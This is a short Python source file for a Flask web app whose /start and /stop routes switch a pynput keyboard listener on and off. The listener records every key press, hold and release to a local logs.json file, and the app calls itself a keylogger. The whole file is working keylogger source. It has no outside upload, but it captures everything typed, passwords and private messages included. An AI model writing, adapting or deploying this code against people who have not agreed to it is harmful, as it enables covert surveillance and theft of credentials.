from flask import Flask
from pynput import keyboard
import json

app = Flask(__name__)

key_list = []
listener = None
x = False   # same flag you used

def update_json_file(key_list):
    with open('logs.json', 'w') as key_log:
        json.dump(key_list, key_log)

def on_press(key):
    global x, key_list
    if not x:
        key_list.append({'Pressed': str(key)})
        x = True
    else:
        key_list.append({'Held': str(key)})
    update_json_file(key_list)

def on_release(key):
    global x, key_list
    key_list.append({'Released': str(key)})
    x = False
    update_json_file(key_list)

@app.route("/start")
def start_keylogger():
    global listener
    if listener is None:
        listener = keyboard.Listener(
            on_press=on_press,
            on_release=on_release
        )
        listener.start()
    return "Keylogger Started"

@app.route("/stop")
def stop_keylogger():
    global listener
    if listener:
        listener.stop()
        listener = None
    return "Keylogger Stopped"

@app.route("/")
def home():
    return open("index.html").read()

if __name__ == "__main__":
    app.run(debug=True)
